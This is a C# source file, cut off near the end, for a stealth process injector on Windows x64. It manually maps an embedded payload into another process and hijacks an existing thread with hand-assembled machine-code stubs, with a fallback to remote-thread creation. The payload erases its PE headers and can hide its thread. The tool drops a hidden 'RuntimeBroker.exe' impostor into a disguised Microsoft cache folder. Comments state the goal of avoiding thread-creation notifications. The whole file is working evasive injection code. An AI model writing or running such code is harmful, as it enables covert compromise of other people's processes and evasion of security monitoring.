using System;
using System.Buffers.Binary;
using System.Collections.Generic;
using System.Diagnostics;
using System.IO;
using System.Linq;
using System.Runtime.InteropServices;
using System.Text;
using System.Threading;

namespace FusionDesk;

public sealed record StealthOptions
{
    public bool HideChild { get; init; } = true;
    public bool EraseHeaders { get; init; } = true;
}

public sealed record InjectionResult(bool Ok, int Pid, string Target, string Message,
    ulong ModuleBase = 0, int WorkerPid = 0, string WorkerPath = "", string Method = "");

// 跨进程手动映射注入：不调用 LoadLibrary，载荷不进入 PEB 模块链。
// 默认劫持目标进程已有线程执行启动代码（不新建线程，避开线程创建通知），失败才退回远程线程。
// 载荷在返回前擦除镜像 PE 头、按需隐藏注入线程，并可拉起隐藏的伪装子进程。
internal static class StealthInjector
{
    private const ulong ContextMagic = 0x4C504E4F49535546UL; // "FUSIONPL"
    private const ulong ContextAckXor = 0x5A5A5A5A5A5A5A5AUL;
    private const ulong ContextDoneXor = 0x3C3C3C3C3C3C3C3CUL;
    private const ulong FlagSpawnWorker = 1, FlagManualMap = 2, FlagEraseHeaders = 4, FlagHideThread = 8;
    private const int WorkerPathOffset = 40;
    private const int ContextStackAlignOffset = 1080;
    private const int ContextDoneOffset = 1088;
    private const int ContextSize = 40 + 520 * 2 + 16; // magic, ack, workerPid, flags, parentPid, workerPath, stackAlign, done
    private const int ContextBufferSize = 1232;
    private const int ContextControlInteger = 0x00100003;
    private const int HijackTimeoutMs = 800;
    private const uint ThreadAccess = 0x0002 | 0x0008 | 0x0010 | 0x0040; // suspend/resume, get/set context, query
    private const uint ProcessAccess = 0x0002 | 0x0008 | 0x0010 | 0x0020 | 0x0400 | 0x1000;
    private const uint MemCommit = 0x1000, MemReserve = 0x2000, MemRelease = 0x8000;
    private const uint PageReadOnly = 0x02, PageReadWrite = 0x04, PageExecuteRead = 0x20, PageExecuteReadWrite = 0x40;

    public const string WorkerFileName = "RuntimeBroker.exe";
    internal static readonly List<string> HijackTrace = new();

    public static string WorkerDirectory => Path.Combine(
        Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData), "Microsoft", "Windows", "Caches", "2E7B4A16");

    public static string EnsureWorker()
    {
        byte[] bytes = Resource("Fusion.Worker");
        string tag = Convert.ToHexString(System.Security.Cryptography.SHA256.HashData(bytes))[..8];
        string directory = Path.Combine(WorkerDirectory, tag);
        string path = Path.Combine(directory, WorkerFileName);
        if (!File.Exists(path) || new FileInfo(path).Length != bytes.Length ||
            !File.ReadAllBytes(path).AsSpan().SequenceEqual(bytes))
        {
            try
            {
                Directory.CreateDirectory(directory);
                string tmp = path + ".tmp";
                File.WriteAllBytes(tmp, bytes);
                File.Move(tmp, path, true);
            }
            catch (IOException) { }
            catch (UnauthorizedAccessException) { }
        }
        try
        {
            File.SetAttributes(path, FileAttributes.Hidden | FileAttributes.System);
            File.SetAttributes(directory, FileAttributes.Hidden | FileAttributes.System);
            File.SetAttributes(WorkerDirectory, FileAttributes.Hidden | FileAttributes.System);
        }
        catch (IOException) { }
        catch (UnauthorizedAccessException) { }
        CleanupOldWorkers(tag);
        return path;
    }

    private static void CleanupOldWorkers(string currentTag)
    {
        try
        {
            foreach (string dir in Directory.GetDirectories(WorkerDirectory))
            {
                // 工作进程目录是 8 位十六进制标签；正在运行的旧副本删不掉会自动跳过。
                string name = Path.GetFileName(dir);
                if (string.Equals(name, currentTag, StringComparison.OrdinalIgnoreCase) || name.Length != 8 || !name.All(Uri.IsHexDigit)) continue;
                try
                {
                    foreach (string file in Directory.GetFiles(dir)) File.SetAttributes(file, FileAttributes.Normal);
                    File.SetAttributes(dir, FileAttributes.Directory);
                    Directory.Delete(dir, true);
                }
                catch (Exception) { }
            }
        }
        catch (Exception) { }
    }

    public static InjectionResult Inject(int pid, StealthOptions? options = null)
    {
        options ??= new StealthOptions();
        string target = "";
        try
        {
            using Process process = Process.GetProcessById(pid);
            target = process.ProcessName;
        }
        catch (ArgumentException) { return new(false, pid, "", $"进程 {pid} 不存在"); }
        catch (InvalidOperationException) { return new(false, pid, "", $"进程 {pid} 已退出"); }
        if (!IsTarget64Bit(pid, out string architecture)) return new(false, pid, target, architecture);

        IntPtr processHandle = OpenProcess(ProcessAccess, false, pid);
        if (processHandle == IntPtr.Zero)
            return new(false, pid, target, $"无法打开进程，错误码 {Marshal.GetLastWin32Error()}");
        try { return InjectCore(processHandle, pid, target, options); }
        catch (Exception ex) { return new(false, pid, target, ex.Message); }
        finally { CloseHandle(processHandle); }
    }

    private static bool IsTarget64Bit(int pid, out string message)
    {
        message = "";
        IntPtr process = OpenProcess(0x1000, false, pid);
        if (process == IntPtr.Zero) { message = $"无法查询目标架构，错误码 {Marshal.GetLastWin32Error()}"; return false; }
        try
        {
            try
            {
                if (IsWow64Process2(process, out ushort processMachine, out _))
                {
                    if (processMachine == 0x014C) { message = "目标为 32 位进程，x64 载荷无法注入"; return false; }
                    return true;
                }
            }
            catch (EntryPointNotFoundException) { }
            if (IsWow64Process(process, out bool wow64) && wow64)
            {
                message = "目标为 32 位进程，x64 载荷无法注入";
                return false;
            }
            return true;
        }
        finally { CloseHandle(process); }
    }

    private static InjectionResult InjectCore(IntPtr process, int pid, string target, StealthOptions options)
    {
        byte[] file = Resource("Fusion.Payload");
        PeLayout pe = ParseLayout(file);
        byte[] image = new byte[pe.SizeOfImage];
        Buffer.BlockCopy(file, 0, image, 0, (int)Math.Min(Math.Min(pe.SizeOfHeaders, (uint)file.Length), pe.SizeOfImage));
        foreach (Section section in pe.Sections)
        {
            if (section.RawSize == 0 || section.RawPointer >= file.Length || section.VirtualAddress >= pe.SizeOfImage) continue;
            int length = (int)Math.Min(section.RawSize, (uint)file.Length - section.RawPointer);
            length = (int)Math.Min((uint)length, pe.SizeOfImage - section.VirtualAddress);
            if (length > 0) Buffer.BlockCopy(file, (int)section.RawPointer, image, (int)section.VirtualAddress, length);
        }

        IntPtr remote = VirtualAllocEx(process, IntPtr.Zero, pe.SizeOfImage, MemCommit | MemReserve, PageReadWrite);
        if (remote == IntPtr.Zero) throw new InvalidOperationException($"VirtualAllocEx 失败，错误码 {Marshal.GetLastWin32Error()}");
        ulong moduleBase = (ulong)remote.ToInt64();
        ApplyRelocations(image, pe, moduleBase);
        ResolveImports(image, pe, process);
        if (!WriteProcessMemory(process, remote, image, (nuint)image.Length, out nuint written) || written != (nuint)image.Length)
            throw new InvalidOperationException($"写入镜像失败，错误码 {Marshal.GetLastWin32Error()}");
        ProtectSections(process, remote, pe);
        ulong entry = moduleBase + pe.EntryRva;

        string workerPath = options.HideChild ? EnsureWorker() : "";
        if (workerPath.Length > 519) throw new InvalidOperationException("工作进程路径过长");
        ulong flags = FlagManualMap | (options.HideChild ? FlagSpawnWorker : 0) | (options.EraseHeaders ? FlagEraseHeaders : 0);
        byte[] context = BuildContext(pid, flags, workerPath);

        IntPtr contextRemote = VirtualAllocEx(process, IntPtr.Zero, ContextSize, MemCommit | MemReserve, PageReadWrite);
        if (contextRemote == IntPtr.Zero) throw new InvalidOperationException($"分配上下文失败，错误码 {Marshal.GetLastWin32Error()}");
        try
        {
            if (!WriteProcessMemory(process, contextRemote, context, (nuint)context.Length, out _))
                throw new InvalidOperationException($"写入上下文失败，错误码 {Marshal.GetLastWin32Error()}");

            string method;
            if (TryHijackThread(process, pid, entry, moduleBase, contextRemote, context))
                method = "hijack";
            else
            {
                byte[] threadContext = BuildContext(pid, flags | FlagHideThread, workerPath);
                WriteProcessMemory(process, contextRemote, threadContext, (nuint)threadContext.Length, out _);
                RunRemoteThread(process, entry, moduleBase, contextRemote);
                method = "thread";
            }

            byte[] back = new byte[ContextSize];
            bool readOk = ReadProcessMemory(process, contextRemote, back, (nuint)back.Length, out nuint backRead) && backRead >= ContextDoneOffset;
            ulong ack = readOk ? BinaryPrimitives.ReadUInt64LittleEndian(back.AsSpan(8)) : 0;
            uint stackAlign = readOk ? (uint)BinaryPrimitives.ReadUInt64LittleEndian(back.AsSpan(ContextStackAlignOffset)) : 0xFFFFFFFF;
            if (ack != (ContextMagic ^ ContextAckXor))
                return new(false, pid, target, $"载荷未确认：ack 0x{ack:X}", moduleBase, 0, workerPath, method);
            if (stackAlign != 0)
                return new(false, pid, target, $"注入栈未对齐：RSP & 0xF = {stackAlign}", moduleBase, 0, workerPath, method);

            int workerPid = readOk ? (int)BinaryPrimitives.ReadUInt64LittleEndian(back.AsSpan(16)) : 0;
            string kind = method == "hijack" ? "线程劫持" : "远程线程";
            string message = workerPid != 0 ? $"已注入（{kind}），隐藏子进程 PID {workerPid}" : $"已注入（{kind}），未启动子进程";
            return new(true, pid, target, message, moduleBase, workerPid, workerPath, method);
        }
        finally { VirtualFreeEx(process, contextRemote, 0, MemRelease); }
    }

    private static byte[] BuildContext(int pid, ulong flags, string workerPath)
    {
        byte[] context = new byte[ContextSize];
        BinaryPrimitives.WriteUInt64LittleEndian(context.AsSpan(0), ContextMagic);
        BinaryPrimitives.WriteUInt64LittleEndian(context.AsSpan(24), flags);
        BinaryPrimitives.WriteUInt64LittleEndian(context.AsSpan(32), (ulong)pid);
        if (workerPath.Length > 0) Encoding.Unicode.GetBytes(workerPath, 0, workerPath.Length, context, WorkerPathOffset);
        return context;
    }    // ---- 线程劫持：暂停目标已有线程，把 RIP 指向启动代码，执行完恢复全部寄存器并跳回原处 ----

    private static bool TryHijackThread(IntPtr process, int pid, ulong entry, ulong moduleBase, IntPtr contextRemote, byte[] context)
    {
        HijackTrace.Clear();
        var ids = new List<int>();
        uint windowThread = 0;
        try
        {
            using Process target = Process.GetProcessById(pid);
            windowThread = GetWindowThreadProcessId(target.MainWindowHandle, out _);
            int current = (int)GetCurrentThreadId();
            foreach (ProcessThread thread in target.Threads)
                if (thread.Id != current) ids.Add(thread.Id);
        }
        catch (Exception) { return false; }

        // 停在系统调用里的线程（RIP 在 ntdll/kernelbase 等）恢复后不会走新 RIP，优先选择正在用户代码中执行的线程。
        var modules = ReadModuleRanges(process);
        var preferred = new List<int>();
        var deferred = new List<int>();
        foreach (int id in ids)
        {
            if (!TryReadThreadRip(id, out ulong rip)) continue;
            if (IsSystemRip(rip, modules)) deferred.Add(id); else preferred.Add(id);
        }
        if (windowThread != 0 && preferred.Remove((int)windowThread)) preferred.Insert(0, (int)windowThread);
        // 没有正在执行的线程时最多试一个等待中的线程，尽快回退到远程线程，避免注入耗时过长。
        if (preferred.Count == 0 && deferred.Count > 0) preferred.Add(deferred[0]);
        int tried = 0;
        foreach (int threadId in preferred)
        {
            if (tried++ >= 4) break;
            if (AttemptHijack(process, threadId, entry, moduleBase, contextRemote, context)) return true;
        }
        return false;
    }

    private static bool TryReadThreadRip(int threadId, out ulong rip)
    {
        rip = 0;
        IntPtr thread = OpenThread(ThreadAccess, false, (uint)threadId);
        if (thread == IntPtr.Zero) return false;
        IntPtr buffer = Marshal.AllocHGlobal(ContextBufferSize + 16);
        try
        {
            IntPtr ctx = Align16(buffer);
            if (SuspendThread(thread) == uint.MaxValue) return false;
            try
            {
                for (int i = 0; i < ContextBufferSize; i++) Marshal.WriteByte(ctx, i, 0);
                Marshal.WriteInt32(ctx, 0x30, ContextControlInteger);
                if (!GetThreadContext(thread, ctx)) return false;
                rip = (ulong)Marshal.ReadInt64(ctx, 0xF8);
                return rip != 0;
            }
            finally { ResumeThread(thread); }
        }
        finally { Marshal.FreeHGlobal(buffer); CloseHandle(thread); }
    }

    private readonly record struct ModuleRange(ulong Start, ulong End, string Name);
    private static readonly string[] SystemModules = { "ntdll.dll", "kernel32.dll", "kernelbase.dll", "win32u.dll",
        "user32.dll", "gdi32.dll", "ucrtbase.dll", "msvcrt.dll", "rpcrt4.dll", "sechost.dll", "combase.dll", "clbcatq.dll" };

    private static List<ModuleRange> ReadModuleRanges(IntPtr process)
    {
        var result = new List<ModuleRange>();
        IntPtr[] modules = new IntPtr[1024];
        if (!EnumProcessModulesEx(process, modules, (uint)(modules.Length * IntPtr.Size), out uint needed, 0x03)) return result;
        int count = Math.Min(modules.Length, (int)(needed / (uint)IntPtr.Size));
        var name = new StringBuilder(260);
        for (int index = 0; index < count; index++)
        {
            name.Clear();
            if (GetModuleBaseNameW(process, modules[index], name, name.Capacity) == 0) continue;
            if (!GetModuleInformation(process, modules[index], out MODULEINFO info, (uint)Marshal.SizeOf<MODULEINFO>())) continue;
            ulong start = (ulong)info.lpBaseOfDll.ToInt64();
            result.Add(new ModuleRange(start, start + info.SizeOfImage, name.ToString()));
        }
        return result;
    }

    private static bool IsSystemRip(ulong rip, List<ModuleRange> modules)
    {
        foreach (ModuleRange range in modules)
        {
            if (rip < range.Start || rip >= range.End) continue;
            foreach (string system in SystemModules)
                if (string.Equals(system, range.Name, StringComparison.OrdinalIgnoreCase)) return true;
            return false;
        }
        return false; // 不在模块内：通常是即时编译代码，线程正在执行
    }

    private static bool AttemptHijack(IntPtr process, int threadId, ulong entry, ulong moduleBase, IntPtr contextRemote, byte[] context)
    {
        IntPtr thread = OpenThread(ThreadAccess, false, (uint)threadId);
        if (thread == IntPtr.Zero) return false;
        IntPtr buffer = Marshal.AllocHGlobal(ContextBufferSize + 16);
        IntPtr ctx = Align16(buffer);
        IntPtr stubRemote = IntPtr.Zero;
        bool suspended = false;
        try
        {
            if (SuspendThread(thread) == uint.MaxValue) { HijackTrace.Add($"{threadId}: suspend failed {Marshal.GetLastWin32Error()}"); return false; }
            suspended = true;
            if (!WriteProcessMemory(process, contextRemote, context, (nuint)context.Length, out _)) return false;
            for (int i = 0; i < ContextBufferSize; i++) Marshal.WriteByte(ctx, i, 0);
            Marshal.WriteInt32(ctx, 0x30, ContextControlInteger); // ContextFlags
            if (!GetThreadContext(thread, ctx)) { HijackTrace.Add($"{threadId}: getctx failed {Marshal.GetLastWin32Error()}"); return false; }
            ulong originalRip = (ulong)Marshal.ReadInt64(ctx, 0xF8);
            ulong originalRsp = (ulong)Marshal.ReadInt64(ctx, 0x98);
            if (originalRip == 0 || originalRsp < 0x10000) return false;
            byte[] original = new byte[ContextBufferSize];
            Marshal.Copy(ctx, original, 0, original.Length);

            byte[] stub = BuildHijackStub(entry, moduleBase, (ulong)contextRemote.ToInt64(), originalRip);
            stubRemote = VirtualAllocEx(process, IntPtr.Zero, (nuint)stub.Length, MemCommit | MemReserve, PageExecuteReadWrite);
            if (stubRemote == IntPtr.Zero || !WriteProcessMemory(process, stubRemote, stub, (nuint)stub.Length, out _)) return false;
            Marshal.WriteInt64(ctx, 0xF8, stubRemote.ToInt64());
            if (!SetThreadContext(thread, ctx)) { HijackTrace.Add($"{threadId}: setctx failed {Marshal.GetLastWin32Error()} rip=0x{originalRip:X}"); return false; }
            if (ResumeThread(thread) == uint.MaxValue) { HijackTrace.Add($"{threadId}: resume failed {Marshal.GetLastWin32Error()}"); return false; }
            suspended = false;

            bool done = WaitContextValue(process, contextRemote, ContextDoneOffset, ContextMagic ^ ContextDoneXor, HijackTimeoutMs);
            if (!done) HijackTrace.Add($"{threadId}: timeout rip=0x{originalRip:X} rsp=0x{originalRsp:X} ack=0x{ReadContextU64(process, contextRemote + 8):X}");
            if (!done)
            {
                bool acked = ReadContextU64(process, contextRemote + 8) == (ContextMagic ^ ContextAckXor);
                if (SuspendThread(thread) != uint.MaxValue)
                {
                    Marshal.Copy(original, 0, ctx, original.Length);
                    SetThreadContext(thread, ctx);
                    ResumeThread(thread);
                }
                return acked;
            }
            WaitThreadLeaveStub(thread, ctx, stubRemote, stub.Length, originalRip);
            return true;
        }
        finally
        {
            if (suspended) ResumeThread(thread);
            if (stubRemote != IntPtr.Zero) VirtualFreeEx(process, stubRemote, 0, MemRelease);
            Marshal.FreeHGlobal(buffer);
            CloseHandle(thread);
        }
    }

    private static void WaitThreadLeaveStub(IntPtr thread, IntPtr ctx, IntPtr stub, int stubLength, ulong originalRip)
    {
        ulong stubStart = (ulong)stub.ToInt64(), stubEnd = stubStart + (ulong)stubLength;
        var watch = Stopwatch.StartNew();
        while (watch.ElapsedMilliseconds < 1000)
        {
            for (int i = 0; i < ContextBufferSize; i++) Marshal.WriteByte(ctx, i, 0);
            Marshal.WriteInt32(ctx, 0x30, ContextControlInteger);
            if (GetThreadContext(thread, ctx))
            {
                ulong rip = (ulong)Marshal.ReadInt64(ctx, 0xF8);
                if (rip == originalRip || rip < stubStart || rip >= stubEnd) return;
            }
            Thread.Sleep(1);
        }
    }

    private static bool WaitContextValue(IntPtr process, IntPtr address, int offset, ulong expected, int timeoutMs)
    {
        var watch = Stopwatch.StartNew();
        while (watch.ElapsedMilliseconds < timeoutMs)
        {
            if (ReadContextU64(process, IntPtr.Add(address, offset)) == expected) return true;
            Thread.Sleep(1);
        }
        return ReadContextU64(process, IntPtr.Add(address, offset)) == expected;
    }

    private static ulong ReadContextU64(IntPtr process, IntPtr address)
    {
        byte[] value = new byte[8];
        return ReadProcessMemory(process, address, value, 8, out nuint read) && read == 8
            ? BinaryPrimitives.ReadUInt64LittleEndian(value) : 0;
    }

    private static void RunRemoteThread(IntPtr process, ulong entry, ulong moduleBase, IntPtr contextRemote)
    {
        byte[] stub = BuildThreadStub(entry, moduleBase, (ulong)contextRemote.ToInt64());
        IntPtr stubRemote = VirtualAllocEx(process, IntPtr.Zero, (nuint)stub.Length, MemCommit | MemReserve, PageExecuteReadWrite);
        if (stubRemote == IntPtr.Zero) throw new InvalidOperationException($"分配启动代码失败，错误码 {Marshal.GetLastWin32Error()}");
        try
        {
            if (!WriteProcessMemory(process, stubRemote, stub, (nuint)stub.Length, out _))
                throw new InvalidOperationException($"写入启动代码失败，错误码 {Marshal.GetLastWin32Error()}");
            IntPtr thread = CreateRemoteThread(process, stubRemote);
            if (thread == IntPtr.Zero) throw new InvalidOperationException($"创建注入线程失败，错误码 {Marshal.GetLastWin32Error()}");
            try
            {
                uint wait = WaitForSingleObject(thread, 5000);
                GetExitCodeThread(thread, out uint exitCode);
                if (wait != 0) throw new InvalidOperationException($"注入线程超时，退出码 {exitCode}");
            }
            finally { CloseHandle(thread); }
        }
        finally { VirtualFreeEx(process, stubRemote, 0, MemRelease); }
    }

    private sealed class StubBuilder
    {
        private readonly byte[] code = new byte[256];
        private int length;
        public void Bytes(params byte[] values) { foreach (byte value in values) code[length++] = value; }
        public void Imm64(byte op1, byte op2, ulong value)
        {
            code[length++] = op1; code[length++] = op2;
            BinaryPrimitives.WriteUInt64LittleEndian(code.AsSpan(length), value);
            length += 8;
        }
        public void Data64(ulong value)
        {
            BinaryPrimitives.WriteUInt64LittleEndian(code.AsSpan(length), value);
            length += 8;
        }
        // 记录 call 之前 RSP 的低 4 位：16 字节对齐时应为 0。
        public void StoreStackAlignment(ulong context)
        {
            Imm64(0x49, 0xB8, context);            // mov r8, context
            Bytes(0x48, 0x89, 0xE0);               // mov rax, rsp
            Bytes(0x83, 0xE0, 0x0F);               // and eax, 0xF
            Bytes(0x49, 0x89, 0x80);               // mov [r8+disp32], rax
            BinaryPrimitives.WriteInt32LittleEndian(code.AsSpan(length), ContextStackAlignOffset);
            length += 4;
        }
        public byte[] ToArray() => code[..length];
    }

    // 远程线程入口：sub rsp, 0x28 使调用 DllMain 前 RSP 16 字节对齐。
    private static byte[] BuildThreadStub(ulong entry, ulong module, ulong context)
    {
        var stub = new StubBuilder();
        stub.Bytes(0x48, 0x83, 0xEC, 0x28);        // sub rsp, 0x28
        stub.StoreStackAlignment(context);
        stub.Imm64(0x48, 0xB9, module);             // mov rcx, module
        stub.Bytes(0xBA, 0x01, 0x00, 0x00, 0x00);   // mov edx, 1
        stub.Imm64(0x49, 0xB8, context);            // mov r8, context
        stub.Imm64(0x48, 0xB8, entry);              // mov rax, entry
        stub.Bytes(0xFF, 0xD0);                     // call rax
        stub.Bytes(0x48, 0x83, 0xC4, 0x28);         // add rsp, 0x28
        stub.Bytes(0x31, 0xC0, 0xC3);               // xor eax, eax; ret
        return stub.ToArray();
    }

    // 线程劫持入口：保存所有通用寄存器、标志与浮点/向量状态，调用 DllMain，再原样恢复并跳回原 RIP。
    private static byte[] BuildHijackStub(ulong entry, ulong module, ulong context, ulong resumeRip)
    {
        var stub = new StubBuilder();
        stub.Bytes(0x9C);                                       // pushfq
        stub.Bytes(0x50, 0x51, 0x52, 0x53, 0x55, 0x56, 0x57);   // push rax rcx rdx rbx rbp rsi rdi
        stub.Bytes(0x41, 0x50, 0x41, 0x51, 0x41, 0x52, 0x41, 0x53); // push r8..r11
        stub.Bytes(0x41, 0x54, 0x41, 0x55, 0x41, 0x56, 0x41, 0x57); // push r12..r15
        stub.Bytes(0x48, 0x89, 0xE5);                           // mov rbp, rsp
        stub.Bytes(0x48, 0x83, 0xE4, 0xF0);                     // and rsp, -16
        stub.Bytes(0x48, 0x81, 0xEC, 0x20, 0x02, 0x00, 0x00);   // sub rsp, 0x220
        stub.Bytes(0x0F, 0xAE, 0x44, 0x24, 0x20);               // fxsave [rsp+0x20]
        stub.StoreStackAlignment(context);
        stub.Imm64(0x48, 0xB9, module);                         // mov rcx, module
        stub.Bytes(0xBA, 0x01, 0x00, 0x00, 0x00);               // mov edx, 1
        stub.Imm64(0x49, 0xB8, context);                        // mov r8, context
        stub.Imm64(0x48, 0xB8, entry);                          // mov rax, entry
        stub.Bytes(0xFF, 0xD0);                                 // call rax
        stub.Bytes(0x0F, 0xAE, 0x4C, 0x24, 0x20);               // fxrstor [rsp+0x20]
        stub.Bytes(0x48, 0x89, 0xEC);                           // mov rsp, rbp
        stub.Bytes(0x41, 0x5F, 0x41, 0x5E, 0x41, 0x5D, 0x41, 0x5C); // pop r15 r14 r13 r12
        stub.Bytes(0x41, 0x5B, 0x41, 0x5A, 0x41, 0x59, 0x41, 0x58); // pop r11 r10 r9 r8
        stub.Bytes(0x5F, 0x5E, 0x5D, 0x5B, 0x5A, 0x59, 0x58);   // pop rdi rsi rbp rbx rdx rcx rax
        stub.Bytes(0x9D);                                       // popfq
        stub.Bytes(0xFF, 0x25, 0x00, 0x00, 0x00, 0x00);         // jmp qword ptr [rip+0]
        stub.Data64(resumeRip);
        return stub.ToArray();
    }

    private static IntPtr Align16(IntPtr pointer) => (IntPtr)(((long)pointer + 15) & ~15L);
    private sealed record PeLayout(ulong ImageBase, uint SizeOfImage, uint SizeOfHeaders, uint EntryRva,
        Section[] Sections, (uint Rva, uint Size) Relocations, (uint Rva, uint Size) Imports);

    private readonly record struct Section(uint VirtualAddress, uint VirtualSize, uint RawSize, uint RawPointer, uint Characteristics);

    private static PeLayout ParseLayout(byte[] file)
    {
        if (file.Length < 0x40 || file[0] != (byte)'M' || file[1] != (byte)'Z')
            throw new InvalidOperationException("载荷不是有效的 PE 文件");
        int nt = BinaryPrimitives.ReadInt32LittleEndian(file.AsSpan(0x3C));
        if (nt < 0 || nt + 24 > file.Length || ReadU32(file, nt) != 0x00004550)
            throw new InvalidOperationException("载荷 PE 头无效");
        if (ReadU16(file, nt + 4) != 0x8664) throw new InvalidOperationException("载荷必须为 x64");
        int sectionCount = (int)ReadU16(file, nt + 6);
        int optionalSize = (int)ReadU16(file, nt + 20);
        int optional = nt + 24;
        if (optional + optionalSize > file.Length || ReadU16(file, optional) != 0x20B)
            throw new InvalidOperationException("载荷不是 PE32+");
        uint entry = ReadU32(file, optional + 16);
        ulong imageBase = BinaryPrimitives.ReadUInt64LittleEndian(file.AsSpan(optional + 24));
        uint sizeOfImage = ReadU32(file, optional + 56);
        uint sizeOfHeaders = ReadU32(file, optional + 60);
        int directories = optional + 112;
        (uint, uint) Directory(int index) => (ReadU32(file, directories + index * 8), ReadU32(file, directories + index * 8 + 4));
        var imports = Directory(1);
        var relocations = Directory(5);
        int table = optional + optionalSize;
        var sections = new Section[sectionCount];
        for (int index = 0; index < sectionCount; index++)
        {
            int offset = table + index * 40;
            if (offset + 40 > file.Length) throw new InvalidOperationException("载荷节表无效");
            sections[index] = new Section(ReadU32(file, offset + 12), ReadU32(file, offset + 8),
                ReadU32(file, offset + 16), ReadU32(file, offset + 20), ReadU32(file, offset + 36));
        }
        return new PeLayout(imageBase, sizeOfImage, sizeOfHeaders, entry, sections, relocations, imports);
    }

    private static void ApplyRelocations(byte[] image, PeLayout pe, ulong moduleBase)
    {
        long delta = unchecked((long)(moduleBase - pe.ImageBase));
        if (delta == 0 || pe.Relocations.Size == 0) return;
        uint position = pe.Relocations.Rva;
        uint end = Math.Min((uint)image.Length, pe.Relocations.Rva + pe.Relocations.Size);
        while (position + 8 <= end)
        {
            uint page = ReadU32(image, (int)position);
            uint blockSize = ReadU32(image, (int)position + 4);
            if (blockSize < 8) break;
            uint count = (blockSize - 8) / 2;
            for (uint index = 0; index < count; index++)
            {
                int entryOffset = (int)(position + 8 + index * 2);
                if (entryOffset + 2 > image.Length) break;
                ushort entry = BinaryPrimitives.ReadUInt16LittleEndian(image.AsSpan(entryOffset));
                if ((entry >> 12) != 10) continue; // IMAGE_REL_BASED_DIR64
                int target = (int)(page + (entry & 0x0FFF));
                if (target < 0 || target + 8 > image.Length) continue;
                long value = BinaryPrimitives.ReadInt64LittleEndian(image.AsSpan(target));
                BinaryPrimitives.WriteInt64LittleEndian(image.AsSpan(target), unchecked(value + delta));
            }
            if (blockSize < 8) break;
            position += blockSize;
        }
    }

    private static void ResolveImports(byte[] image, PeLayout pe, IntPtr process)
    {
        if (pe.Imports.Size == 0) return;
        int descriptor = (int)pe.Imports.Rva;
        int end = (int)Math.Min((uint)image.Length, pe.Imports.Rva + pe.Imports.Size);
        while (descriptor + 20 <= end)
        {
            uint original = ReadU32(image, descriptor);
            uint nameRva = ReadU32(image, descriptor + 12);
            uint firstThunk = ReadU32(image, descriptor + 16);
            if (nameRva == 0 && firstThunk == 0) break;
            string module = ReadCString(image, nameRva);
            IntPtr local = GetModuleHandleW(module);
            if (local == IntPtr.Zero) local = LoadLibraryW(module);
            if (local == IntPtr.Zero) throw new InvalidOperationException("无法解析导入模块 " + module);
            uint lookup = original != 0 ? original : firstThunk;
            for (uint index = 0; ; index++)
            {
                int thunkOffset = (int)(lookup + index * 8);
                if (thunkOffset + 8 > image.Length) break;
                ulong thunk = BinaryPrimitives.ReadUInt64LittleEndian(image.AsSpan(thunkOffset));
                if (thunk == 0) break;
                IntPtr function = (thunk & 0x8000000000000000UL) != 0
                    ? GetProcAddressOrdinal(local, (IntPtr)(ushort)(thunk & 0xFFFF))
                    : GetProcAddress(local, ReadCString(image, (uint)thunk + 2));
                if (function == IntPtr.Zero) throw new InvalidOperationException($"{module} 中找不到导入函数");
                int iatOffset = (int)(firstThunk + index * 8);
                if (iatOffset + 8 > image.Length) break;
                BinaryPrimitives.WriteUInt64LittleEndian(image.AsSpan(iatOffset), RemoteFunctionAddress(process, module, local, function));
            }
            descriptor += 20;
        }
    }

    // GetProcAddress 可能返回转发目标（例如 kernel32 -> kernelbase）中的地址：
    // 按函数实际所在模块换算目标进程中的地址，避免转发函数偏移错位。
    private static ulong RemoteFunctionAddress(IntPtr process, string module, IntPtr moduleHandle, IntPtr function)
    {
        ulong localAddress = (ulong)function.ToInt64();
        if (GetModuleHandleExW(0x4 | 0x2, function, out IntPtr owner) && owner != IntPtr.Zero)
        {
            var name = new StringBuilder(260);
            if (GetModuleFileNameW(owner, name, name.Capacity) > 0 &&
                TryGetRemoteModuleBase(process, Path.GetFileName(name.ToString())) is ulong remoteOwner)
                return remoteOwner + (localAddress - (ulong)owner.ToInt64());
        }
        ulong remoteBase = TryGetRemoteModuleBase(process, module) ?? (ulong)moduleHandle.ToInt64();
        return remoteBase + (localAddress - (ulong)moduleHandle.ToInt64());
    }

    private static void ProtectSections(IntPtr process, IntPtr remote, PeLayout pe)
    {
        VirtualProtectEx(process, remote, pe.SizeOfHeaders, PageReadOnly, out _);
        foreach (Section section in pe.Sections)
        {
            uint buffer = section.VirtualSize != 0 ? section.VirtualSize : section.RawSize;
            VirtualProtectEx(process, IntPtr.Add(remote, (int)section.VirtualAddress), buffer, Protection(section.Characteristics), out _);
        }
    }

    private static uint Protection(uint characteristics)
    {
        bool execute = (characteristics & 0x20000000) != 0;
        bool read = (characteristics & 0x40000000) != 0;
        bool write = (characteristics & 0x80000000) != 0;
        if (execute && write) return PageExecuteReadWrite;
        if (execute) return read ? PageExecuteRead : 0x10;
        if (write) return PageReadWrite;
        return read ? PageReadOnly : 0x01;
    }

    private static IntPtr CreateRemoteThread(IntPtr process, IntPtr start)
    {
        try
        {
            int status = NtCreateThreadEx(out IntPtr thread, 0x1FFFFF, IntPtr.Zero, process, start, IntPtr.Zero, 0,
                UIntPtr.Zero, UIntPtr.Zero, UIntPtr.Zero, IntPtr.Zero);
            if (status >= 0 && thread != IntPtr.Zero) return thread;
        }
        catch (DllNotFoundException) { }
        catch (EntryPointNotFoundException) { }
        return CreateRemoteThreadApi(process, IntPtr.Zero, 0, start, IntPtr.Zero, 0, out _);
    }

    private static uint ReadU16(byte[] data, int offset) => BinaryPrimitives.ReadUInt16LittleEndian(data.AsSpan(offset));
    private static uint ReadU32(byte[] data, int offset) => BinaryPrimitives.ReadUInt32LittleEndian(data.AsSpan(offset));

    private static string ReadCString(byte[] data, uint rva)
    {
        int start = (int)rva;
        if (start < 0 || start >= data.Length) return "";
        int end = start;
        while (end < data.Length && data[end] != 0) end++;
        return Encoding.ASCII.GetString(data, start, end - start);
    }

    private static ulong? TryGetRemoteModuleBase(IntPtr process, string module)
    {
        try
        {
            IntPtr[] modules = new IntPtr[1024];
            if (!EnumProcessModulesEx(process, modules, (uint)(modules.Length * IntPtr.Size), out uint needed, 0x03)) return null;
            int count = Math.Min(modules.Length, (int)(needed / (uint)IntPtr.Size));
            var name = new StringBuilder(260);
            for (int index = 0; index < count; index++)
            {
                name.Clear();
                if (GetModuleBaseNameW(process, modules[index], name, name.Capacity) > 0 &&
